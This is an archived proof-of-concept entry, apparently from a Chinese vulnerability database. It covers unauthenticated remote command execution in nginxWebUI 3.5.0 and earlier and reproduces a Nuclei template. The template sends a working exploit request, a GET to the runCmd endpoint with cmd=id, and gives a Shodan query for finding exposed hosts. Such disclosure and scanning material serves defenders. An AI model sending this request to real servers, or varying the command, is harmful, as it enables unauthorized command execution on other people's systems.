---
title: 'nginxwebui-runcmd-rce: nginxWebUI ≤ 3.5.0 runCmd - Remote Command Execution'
cve: ''
severity: 高危
type: ''
vendor: ''
product: nginxwebui
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/nginxwebui-runcmd-rce.yaml
biupoc_url: https://poc.biu.life/ti/KpJFiVARwImt41DLVdIj70RvDV5Vuq6Fi27FhyB4WBVig_skWNPJmfrW1yiNE3GvJu05YxQMyHsYBGSvbK_T85AAOmYV-dcpSFz8e30mREh4Gl5O3byvfI-eXROTIWzpQCE
references:
- https://docs.escape.tech/documentation/platform/vulnerabilities/nginxwebui_runcmd_rce/
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/other/nginxwebui-runcmd-rce.yaml
- https://www.sangfor.com/farsight-labs-threat-intelligence/cybersecurity/nginxwebui-runcmd-remote-command-execution-vulnerability
- https://s4e.io/tools/nginxwebui-runcmd-remote-code-execution-scanner
- https://medium.com/@tvvzvpb186/0day-vulnerability-found-in-nginxwebui-remote-code-execution-rce-exploit-04ded20f090f
- https://github.com/komomon/nginxWebUI_runCmd_RCE
- https://www.ctfiot.com/122889.html
- https://github.com/Lserein/NginxWebUI
---

# nginxwebui-runcmd-rce: nginxWebUI ≤ 3.5.0 runCmd - Remote Command Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/KpJFiVARwImt41DLVdIj70RvDV5Vuq6Fi27FhyB4WBVig_skWNPJmfrW1yiNE3GvJu05YxQMyHsYBGSvbK_T85AAOmYV-dcpSFz8e30mREh4Gl5O3byvfI-eXROTIWzpQCE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：nginxwebui
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

nginxWebUI’s runCmd feature and is caused by incomplete validation of user input. Attackers can exploit the vulnerability by crafting malicious data to execute arbitrary commands on a vulnerable server without authorization.

## PoC

```yaml
id: nginxwebui-runcmd-rce

info:
  name: nginxWebUI ≤ 3.5.0 runCmd - Remote Command Execution
  author: DhiyaneshDk
  severity: critical
  description: |
    nginxWebUI’s runCmd feature and is caused by incomplete validation of user input. Attackers can exploit the vulnerability by crafting malicious data to execute arbitrary commands on a vulnerable server without authorization.
  reference:
    - https://github.com/qingchenhh/qc_poc/blob/main/Goby/nginxWebUI_runCmd_rce.go
    - https://www.ctfiot.com/124166.html
    - https://www.sangfor.com/farsight-labs-threat-intelligence/cybersecurity/nginxwebui-runcmd-remote-command-execution-vulnerability
  metadata:
    verified: true
    max-request: 1
    shodan-query: html:"nginxWebUI"
  tags: nginx,nginxwebui,rce,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/AdminPage/conf/runCmd?cmd=id"

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - 'uid=\d+\(([^)]+)\) gid=\d+\(([^)]+)\)'

      - type: word
        part: header
        words:
          - "application/json"

      - type: status
        status:
          - 200
# digest: 4a0a004730450220141576222a02701ada02fc9c3255755aa228d30131d1f307a8bde5f26afc714f022100e4c64f39ecf7ae2276773c640d209632dd2b25ce5cc0b9e8a648cca77d9d8fd4:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_nginxwebui-runcmd-rce-nginxwebui-3-5-0-runcmd-remote-command-execution.yaml`](../../pocs/2025/2025_nginxwebui-runcmd-rce-nginxwebui-3-5-0-runcmd-remote-command-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/nginxwebui-runcmd-rce.yaml
- https://docs.escape.tech/documentation/platform/vulnerabilities/nginxwebui_runcmd_rce/
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/other/nginxwebui-runcmd-rce.yaml
- https://www.sangfor.com/farsight-labs-threat-intelligence/cybersecurity/nginxwebui-runcmd-remote-command-execution-vulnerability
- https://s4e.io/tools/nginxwebui-runcmd-remote-code-execution-scanner
- https://medium.com/@tvvzvpb186/0day-vulnerability-found-in-nginxwebui-remote-code-execution-rce-exploit-04ded20f090f
- https://github.com/komomon/nginxWebUI_runCmd_RCE
- https://www.ctfiot.com/122889.html
- https://github.com/Lserein/NginxWebUI
